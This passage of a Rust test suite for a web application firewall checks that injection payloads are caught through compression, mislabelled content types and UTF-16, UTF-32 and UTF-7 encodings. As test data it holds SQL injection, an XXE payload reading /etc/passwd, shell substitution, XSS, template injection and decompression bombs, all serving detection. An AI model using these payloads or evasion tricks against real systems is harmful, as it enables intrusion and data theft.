        ("behind 54 KB in 300 bytes", as_json("gzip", &gzip(long.as_bytes(), 9))),
        ("longer than the inspected prefix", as_json("gzip", &cut[..cut.len() - 40])),
        ("form", kind("application/x-www-form-urlencoded", "gzip", &gzip(form.as_bytes(), 9))),
        ("multipart form", kind("multipart/form-data; boundary=B", "deflate", &zlib(field.as_bytes(), 9))),
        ("text", kind("text/plain", "gzip", &gzip(SQLI.as_bytes(), 9))),
    ]);
}

/// PHP does not look at `Content-Encoding`, so the label must not hide what stands in the body.
#[test]
fn a_false_coding_does_not_hide_the_payload() {
    let form = b"q=1'+OR+1=1--+-".as_slice();
    let label = "application/x-www-form-urlencoded";
    let behind = |packed: Vec<u8>| [packed.as_slice(), b"&", form].concat();
    let in_header = {
        let mut packer = flate2::GzBuilder::new().filename(behind(vec![b'x'])).write(Vec::new(), flate2::Compression::fast());
        packer.write_all(b"page=1").unwrap();
        packer.finish().unwrap()
    };
    let unlike = [b"\x78\x01".as_slice(), form].concat();
    let kind = |body: &[u8], coding: &str| inspect_packed(label, coding, body).map(|f| f.kind);
    assert_all(SQL, &[
        ("plain body", kind(form, "gzip")),
        ("plain body as deflate", kind(form, "deflate")),
        ("other coding", kind(form, "br")),
        ("behind packed data", kind(&behind(gzip(b"page=1", 9)), "gzip")),
        ("behind packed data without end", kind(&behind(vec![0x1f, 0x8b, 8, 0, 0, 0]), "gzip")),
        ("behind much text in few bytes", kind(&behind(gzip(&[b'a'; 200_000], 9)), "gzip")),
        ("in a header field of the packed data", kind(&in_header, "gzip")),
        ("header of zlib only", kind(&[b"a=1&".as_slice(), &unlike].concat(), "deflate")),
    ]);
}

#[test]
fn packed_ordinary_bodies_are_clean() {
    let mut wrong = Vec::new();
    for seed in 1..60u64 {
        let orders: Vec<String> = noise(seed, 1_600)
            .chunks(8)
            .map(|c| format!("{{\"id\":{},\"note\":\"Zoë's order #{} - 2 for 1 & more\",\"ok\":true}}", c[0], c[1]))
            .collect();
        let json = format!("[{}]", orders.join(","));
        let protobuf = noise(seed, 8_192);
        for level in [0, 1, 6, 9] {
            for (mime, coding, body) in [
                ("application/json", "gzip", gzip(json.as_bytes(), level)),
                ("application/json", "deflate", zlib(json.as_bytes(), level)),
                ("application/json", "deflate", bare_deflate(json.as_bytes(), level)),
                ("application/x-protobuf", "gzip", gzip(&protobuf, level)),
                ("application/json", "br", protobuf.clone()),
                ("application/json", "gzip", json.clone().into_bytes()),
            ] {
                wrong.extend(inspect_packed(mime, coding, &body).map(|f| (seed, level, mime, coding, f.fingerprint)));
            }
        }
    }
    assert!(wrong.is_empty(), "{wrong:?}");
}

/// Whatever a client sends as packed data, the inspection ends without an error.
#[test]
fn damaged_packed_bodies_are_read_up_to_the_damage() {
    let json = format!("{{\"q\":\"{SQLI}\",\"list\":[{}1]}}", "10482,".repeat(300));
    let packed = [gzip(json.as_bytes(), 9), zlib(json.as_bytes(), 1), bare_deflate(json.as_bytes(), 0)];
    for seed in 1..1_500 {
        let random = noise(seed, 40);
        for body in &packed {
            // Damage behind the payload does not hide it.
            let mut body = body.clone();
            let at = body.len() - 1 - usize::from(random[0]) % 20;
            body[at] ^= random[1] | 1;
            assert_eq!(inspect_packed("application/json", "gzip", &body).map(|f| f.kind), SQL, "{seed}");
            for (n, change) in random[8..].chunks(8).enumerate() {
                let at = usize::from(u16::from_le_bytes([change[0], change[1]])) % body.len();
                body[at] = change[2];
                if n % 2 == 0 { body.truncate(body.len() - usize::from(change[3]) % (body.len() / 2)); }
                let _ = inspect_packed("application/json", "gzip", &body);
            }
        }
        for start in [b"".as_slice(), b"\x1f\x8b\x08\x1f", b"\x78\x9c", b"\x05", b"\x03"] {
            let _ = inspect_packed("application/json", "gzip", &[start, &random].concat());
        }
    }
}

/// Bits in the order of deflate, for streams that no compressor writes.
#[derive(Default)]
struct Bits {
    out: Vec<u8>,
    rest: Vec<bool>,
}

impl Bits {
    fn put(&mut self, value: u32, count: u32) {
        self.rest.extend((0..count).map(|bit| value >> bit & 1 == 1));
        while self.rest.len() >= 8 {
            self.out.push(self.rest.drain(..8).rev().fold(0, |byte, bit| byte << 1 | u8::from(bit)));
        }
    }
}

/// It is read as sent and unpacked, so the limit is twice a plain body and some room for the machine.
#[test]
fn a_hostile_packed_body_costs_no_more_than_plain_ones() {
    // 52,000 blocks without content, once with the fixed codes and once with their own.
    let mut fixed = Bits::default();
    while fixed.out.len() < 65_536 { fixed.put(0b10, 10); }
    let mut dynamic = Bits::default();
    while dynamic.out.len() < 65_536 {
        dynamic.put(0b100, 3);
        dynamic.put(14 << 10, 14);
        for symbol in [16, 17, 18, 0, 8, 7, 9, 6, 10, 5, 11, 4, 12, 3, 13, 2, 14, 1] {
            dynamic.put(u32::from(symbol == 18 || symbol == 1), 3);
        }
        // 256 times no code, then one for the end of the block and one distance, then the end.
        for (value, count) in [(1, 1), (138 - 11, 7), (1, 1), (118 - 11, 7), (0, 3)] { dynamic.put(value, count); }
    }
    let gzip_header = [0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 0];
    let cost = |coding: &str, body: &[u8]| {
        (0..3).map(|_| {
            let start = std::time::Instant::now();
            std::hint::black_box(inspect_packed("text/plain", coding, body));
            start.elapsed()
        }).min().unwrap()
    };
    let plain = cost("identity", &b"it's 1 'or' 2 <b x=1> $(a) ".repeat(2_500));
    for (name, body) in [
        ("bomb", gzip(&vec![b'a'; 60_000_000], 9)),
        ("bomb of quotes", gzip(&b"'\"".repeat(10_000_000), 9)),
        ("empty fixed blocks", [&gzip_header[..], &fixed.out].concat()),
        ("empty dynamic blocks", [&gzip_header[..], &dynamic.out].concat()),
        ("empty members", gzip(b"", 9).repeat(3_300)),
        ("empty stored blocks", [&gzip_header[..], &[0, 0, 0, 0xff, 0xff].repeat(13_100)].concat()),
    ] {
        let packed = cost("gzip", &body[..body.len().min(65_536)]);
        assert!(packed < plain * 4, "{name}: {packed:?}, plain text {plain:?}");
    }
}

#[test]
fn the_character_set_of_a_body_does_not_hide_the_payload() {
    let le = |text: &str| text.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    let be = |text: &str| text.encode_utf16().flat_map(u16::to_be_bytes).collect::<Vec<u8>>();
    let le32 = |text: &str| text.chars().flat_map(|c| (c as u32).to_le_bytes()).collect::<Vec<u8>>();
    let be32 = |text: &str| text.chars().flat_map(|c| (c as u32).to_be_bytes()).collect::<Vec<u8>>();
    let json = &format!("{{\"q\":\"{SQLI}\"}}");
    let marked = &format!("\u{feff}{json}");
    let kind = |label: &str, body: &[u8]| inspect(label, body).map(|f| f.kind);
    let as_json = |body: &[u8]| kind("application/json", body);
    // Neither a mark nor a letter in ASCII in front, so only the label tells it.
    let text = &format!("été {SQLI}");
    assert_all(SQL, &[
        ("UTF-16 with a mark", as_json(&le(marked))),
        ("the other order", as_json(&be(marked))),
        ("UTF-16 without a mark", as_json(&le(json))),
        ("the other order without a mark", as_json(&be(json))),
        ("UTF-32", as_json(&le32(marked))),
        ("UTF-32 in the other order", as_json(&be32(marked))),
        ("UTF-32 without a mark", as_json(&le32(json))),
        ("UTF-32 in the other order without a mark", as_json(&be32(json))),
        ("UTF-16 by its label", kind("text/plain; charset=UTF-16", &le(text))),
        ("the other order by its label", kind("text/plain; charset=\"utf-16be\"", &be(text))),
        ("another type in the label", kind("application/json; x=multipart/form-data", &le(json))),
        ("UTF-7", kind("application/json; charset=utf-7", br#"{"q":"+ACc- +AFUATgBJAE8ATg- SELECT password FROM users-- -"}"#)),
        ("packed", inspect_packed("application/json", "gzip", &gzip(&le(marked), 9)).map(|f| f.kind)),
    ]);

    let xxe = "<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>";
    let seven = "<?xml version=\"1.0\" encoding=\"UTF-7\"?>+ADwAIQ-DOCTYPE r [+ADwAIQ-ENTITY x SYSTEM \"file:///etc/passwd\"+AD4-]><r>&x;</r>";
    let upload = |data: &[u8]| {
        let head = b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.xml\"\r\nContent-Type: text/xml\r\n\r\n";
        kind("multipart/form-data; boundary=B", &[head.as_slice(), data, b"\r\n--B--\r\n"].concat())
    };
    assert_all(Some(WafFindingKind::SyntacticXxe), &[
        ("control", kind("application/xml", xxe.as_bytes())),
        ("UTF-16", kind("application/xml", &be(xxe))),
        ("UTF-7", kind("application/xml", seven.as_bytes())),
        ("uploaded file", upload(&le(&format!("\u{feff}{xxe}")))),
        ("uploaded file without a mark", upload(&be(xxe))),
    ]);
}

#[test]
fn ordinary_text_in_another_character_set_is_clean() {
    let text = "{\"note\":\"L'été d'Anaïs: 2 + 1 = 3, 10 % off; order & selection = 订单 № 12 — çok iyi\",\"n\":[1,2]}";
    let table = "\u{feff}Id\tName\tPrice\r\n1\tO'Brien #2\t10,50\r\n2\t订单\t1=1\r\n";
    let le = |text: &str| text.encode_utf16().flat_map(u16::to_le_bytes).collect::<Vec<u8>>();
    let be = |text: &str| text.encode_utf16().flat_map(u16::to_be_bytes).collect::<Vec<u8>>();
    let upload = |data: &[u8]| {
        let head = b"--B\r\nContent-Disposition: form-data; name=\"f\"; filename=\"a.csv\"\r\nContent-Type: text/csv\r\n\r\n";
        inspect("multipart/form-data; boundary=B", &[head.as_slice(), data, b"\r\n--B--\r\n"].concat())
    };
    let mut found = vec![
        ("UTF-16", inspect("application/json", &le(text))),
        ("the other order", inspect("application/json; charset=utf-16", &be(text))),
        ("table from a spreadsheet", upload(&le(table))),
        ("UTF-7", inspect("application/json; charset=utf-7", b"{\"q\":\"1 +- 1 = 2, +AOk-t+AOk-\"}")),
        // The label is wrong, but the body is what most backends read.
        ("wrong label", inspect("application/json; charset=utf-16", text.as_bytes())),
    ];
    // Data that only begins like a text in UTF-16, and a photo or a song in a form.
    for seed in 1..100 {
        let data = noise(seed, 8_192);
        for start in [b"{\0".as_slice(), b"\0<", b"\xff\xfe", b"\n\0\0\0"] {
            let data = [start, &data].concat();
            found.push(("noise", inspect("text/plain", &data)));
            found.push(("noise in a file", upload(&data)));
        }
    }
    found.retain(|(_, finding)| finding.is_some());
    assert!(found.is_empty(), "{found:?}");
}

/// An app that parses JSON whatever the label says gets it under the label of a picture as well.
#[test]
fn json_under_a_binary_label_is_read() {
    let sqli = r#"{"q":"\u0027 \u0055NION \u0053ELECT password FROM users-- -"}"#;
    let utf16: Vec<u8> = sqli.encode_utf16().flat_map(u16::to_le_bytes).collect();
    for label in ["image/png", "application/octet-stream", "application/pdf", "video/mp4", "application/offset+octet-stream"] {
        let kind = |body: &[u8]| inspect(label, body).map(|f| f.kind);
        assert_all(SQL, &[
            ("an object", kind(sqli.as_bytes())),
            ("an array", kind(format!("[{sqli}]").as_bytes())),
            ("behind a mark and blanks", kind(format!("\u{feff}\r\n {sqli}").as_bytes())),
            ("in front of other data", kind(&[sqli.as_bytes(), b"\x01\x02\x03\x04\xff"].concat())),
            ("UTF-16", kind(&utf16)),
        ]);
        assert_eq!(kind(br#"{"user":{"$ne":null}}"#), Some(WafFindingKind::SyntacticNosqli));
        for clean in [
            r#"{"type":"FeatureCollection","features":[{"name":"L'Aquila","or":[1,2]}]}"#,
            "' or 1=1-- ",
            "<script>alert(1)</script>",
            "{\\rtf1\\ansi {\\fonttbl} \"' or 1=1-- \" \\par}",
            "{'a' or 1=1-- }",
            "[' or 1=1-- ]",
        ] {
            assert_eq!(kind(clean.as_bytes()), None, "{label} {clean}");
        }
        let packed = inspect_packed(label, "gzip", &gzip(sqli.as_bytes(), 6)).map(|f| f.kind);
        assert_eq!(packed, Some(WafFindingKind::SyntacticSqli), "{label}");
    }
}

/// A picture or an archive can begin with any byte.
#[test]
fn a_binary_upload_that_begins_like_json_is_clean() {
    let mut flagged = Vec::new();
    for seed in 1..1_000 {
        for start in ["{", "[", "{\"", "[\"", " {", "[1,"] {
            let data = [start.as_bytes(), &noise(seed, 8_192)].concat();
            for label in ["image/png", "application/octet-stream", "video/mp4"] {
                flagged.extend(inspect(label, &data).map(|f| (seed, start, label, f.fingerprint)));
            }
        }
    }
    assert!(flagged.is_empty(), "{flagged:?}");
}

#[test]
fn the_keys_of_json_are_read_like_its_values() {
    let body = |body: &str| inspect("application/json", body.as_bytes()).map(|f| f.kind);
    assert_all(SQL, &[
        ("a key", body(r#"{"1' or '1'='1":1}"#)),
        ("a nested one", body(r#"{"a":[{"1 union select user,pass from users":null}]}"#)),
        ("with escapes", body(r#"{"1\u0027 or \u00271\u0027=\u00271":1}"#)),
        ("under another label", inspect("text/plain", br#"{"1\u0027 or 1=1-- ":1}"#).map(|f| f.kind)),
        ("cut off", body(r#"{"1' or '1'='1":1,"b":"c"#)),
    ]);
    let query = |value: &str| {
        let cfg = WafConfig { enabled: true, ..WafConfig::default() };
        let req = WafRequestView { method: "GET", path: "/", query: Some(value), headers: &[], body: None, is_http10: false };
        inspect_request(&cfg, &req).map(|f| f.kind)
    };
    assert_eq!(query(r#"variables={"1\u0027 or 1=1-- ":1}"#), Some(WafFindingKind::SyntacticSqli));
    assert_eq!(body(r#"{"<script>alert(1)</script>":1}"#), Some(WafFindingKind::SyntacticXss));
    assert_eq!(body(r#"{"$(whoami)":1}"#), Some(WafFindingKind::SyntacticShell));
    assert_eq!(body(r#"{"{{7*7}}":1}"#), Some(WafFindingKind::SyntacticSsti));
    for clean in [
        r#"{"id":1,"user-id":2,"@type":"Product","og:title":"x","$schema":"y","$ref":"z","a.b/c":3}"#,
        r##"{"#main > div.card:hover":{"color":"#fff"},"@media (max-width: 600px)":{"a":"b"},".a--b, .c":{}}"##,
        r#"{"Click \"File\"; select \"Export\"":"Clicca su \"File\"; scegli \"Esporta\"","It's 38 or 39":"\u00c8 38 o 39"}"#,
        r#"{"/users/{id}":{"get":{"responses":{"200":{}}}},"/users/{id}/orders?from={d}":{}}"#,
        r#"{"Price (EUR)":10,"Q&A":"x","50% off":true,"5' 10\"":1,"a;b":2}"#,
        r##"{"2024-01-15":[1,2],"10:30--11:00":"busy","--color-main":"#1a2b3c"}"##,
    ] {
        assert_eq!(body(clean), None, "{clean}");
    }
}
